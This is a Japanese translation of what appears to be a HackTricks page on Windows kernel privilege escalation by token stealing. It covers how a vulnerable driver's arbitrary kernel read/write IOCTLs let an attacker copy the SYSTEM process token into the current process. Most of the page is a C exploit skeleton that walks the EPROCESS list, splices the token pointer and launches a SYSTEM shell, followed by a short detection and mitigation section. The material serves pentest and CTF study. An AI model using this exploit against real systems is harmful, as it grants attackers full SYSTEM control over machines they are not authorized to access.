# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows カーネル EoP：任意のカーネル読み取り／書き込みによるトークン窃取

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概要

脆弱なドライバーが、攻撃者にカーネルの任意読み取りや書き込みのプリミティブを提供する IOCTL を公開している場合、SYSTEM アクセストークンを窃取することで、NT AUTHORITY\SYSTEM への権限昇格を実現できることがよくあります。この手法では、SYSTEM プロセスの EPROCESS から Token ポインターをコピーし、現在のプロセスの EPROCESS に書き込みます。<sup>[[2]](#references)</sup>

動作する理由：
- 各プロセスには EPROCESS 構造体があり、その中には（他のフィールドとともに）Token（実際にはトークンオブジェクトへの EX_FAST_REF）が含まれています。
- SYSTEM プロセス（PID 4）は、すべての特権が有効になったトークンを保持しています。
- 現在のプロセスの EPROCESS.Token を SYSTEM トークンポインターに置き換えると、現在のプロセスはただちに SYSTEM として実行されます。<sup>[[1]](#references)</sup>

> EPROCESS 内のオフセットは Windows のバージョンによって異なります。シンボルを使って動的に特定するか、バージョン固有の定数を使用してください。また、EPROCESS.Token は EX_FAST_REF（下位 3 ビットは参照カウントのフラグ）であることも忘れないでください。

## <span class="translation-source-anchor" id="high-level-steps"></span>概要手順

1) ntoskrnl.exe のベースアドレスを特定し、PsInitialSystemProcess のアドレスを解決します。
   - ユーザーモードから NtQuerySystemInformation(SystemModuleInformation) または EnumDeviceDrivers を使って、読み込まれているドライバーのベースアドレスを取得します。
   - シンボルまたはリバースエンジニアリングで得た PsInitialSystemProcess のオフセットをカーネルベースアドレスに加算し、そのアドレスを求めます。
2) PsInitialSystemProcess のポインターを読み取ります。これは SYSTEM の EPROCESS を指すカーネルポインターです。
3) SYSTEM の EPROCESS から UniqueProcessId と ActiveProcessLinks のオフセットを読み取り、EPROCESS 構造体の双方向リンクリスト（ActiveProcessLinks.Flink/Blink）をたどって、UniqueProcessId が GetCurrentProcessId() と一致する EPROCESS を見つけます。次の両方を保持します：
   - EPROCESS_SYSTEM（SYSTEM 用）
   - EPROCESS_SELF（現在のプロセス用）
4) SYSTEM のトークン値を読み取ります：Token_SYS = *(EPROCESS_SYSTEM + TokenOffset)。
   - 下位 3 ビットをマスクします：Token_SYS_masked = Token_SYS & ~0xF（一般的には ~0xF または ~0x7 ですが、ビルドによって異なります。x64 では下位 3 ビットが使われるため、マスクは 0xFFFFFFFFFFFFFFF8 です）。
5) 方法 A（一般的）：現在のトークンの下位 3 ビットを保持して SYSTEM のポインターに結合し、埋め込み参照カウントとの整合性を保ちます。
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) カーネル書き込みプリミティブを使って、Token_NEW を (EPROCESS_SELF + TokenOffset) に書き戻します。
7) これで現在のプロセスは SYSTEM になりました。必要に応じて、新しい cmd.exe または powershell.exe を起動して確認してください。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>疑似コード

以下は、脆弱なドライバーのIOCTLを2つだけ使用する骨組みです。1つはカーネルから8バイト読み取り、もう1つはカーネルへ8バイト書き込みます。お使いのドライバーのインターフェイスに置き換えてください。<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- オフセット：正しいオフセットを取得するには、対象のPDBを使ってWinDbgの`dt nt!_EPROCESS`を実行するか、実行時シンボルローダーを使用してください。むやみにハードコードしないでください。
- マスク：x64では、トークンはEX_FAST_REFです。下位3ビットは参照カウントのビットです。トークンの元の下位ビットを保持すれば、参照カウントの不整合がすぐに発生するのを防げます。
- 安定性：現在のプロセスの権限昇格を優先してください。短命なヘルパープロセスを昇格させると、そのプロセスの終了時にSYSTEM権限を失う可能性があります。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>検出と緩和策
- 強力なIOCTLを公開する、署名のない、または信頼できないサードパーティ製ドライバーの読み込みが根本原因です。
- カーネルドライバーのブロックリスト（HVCI/CI）、DeviceGuard、攻撃対象領域削減ルールにより、脆弱なドライバーの読み込みを防止できます。
- EDRは、任意の読み取り／書き込みを実行する不審なIOCTLシーケンスや、トークンの入れ替えを監視できます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HTB Reaper：書式文字列による情報漏えい＋スタックバッファーオーバーフロー → VirtualAlloc ROP（RCE）とカーネルトークンの窃取](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windowsカーネルエクスプロイト開発（トークン窃取の例）](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
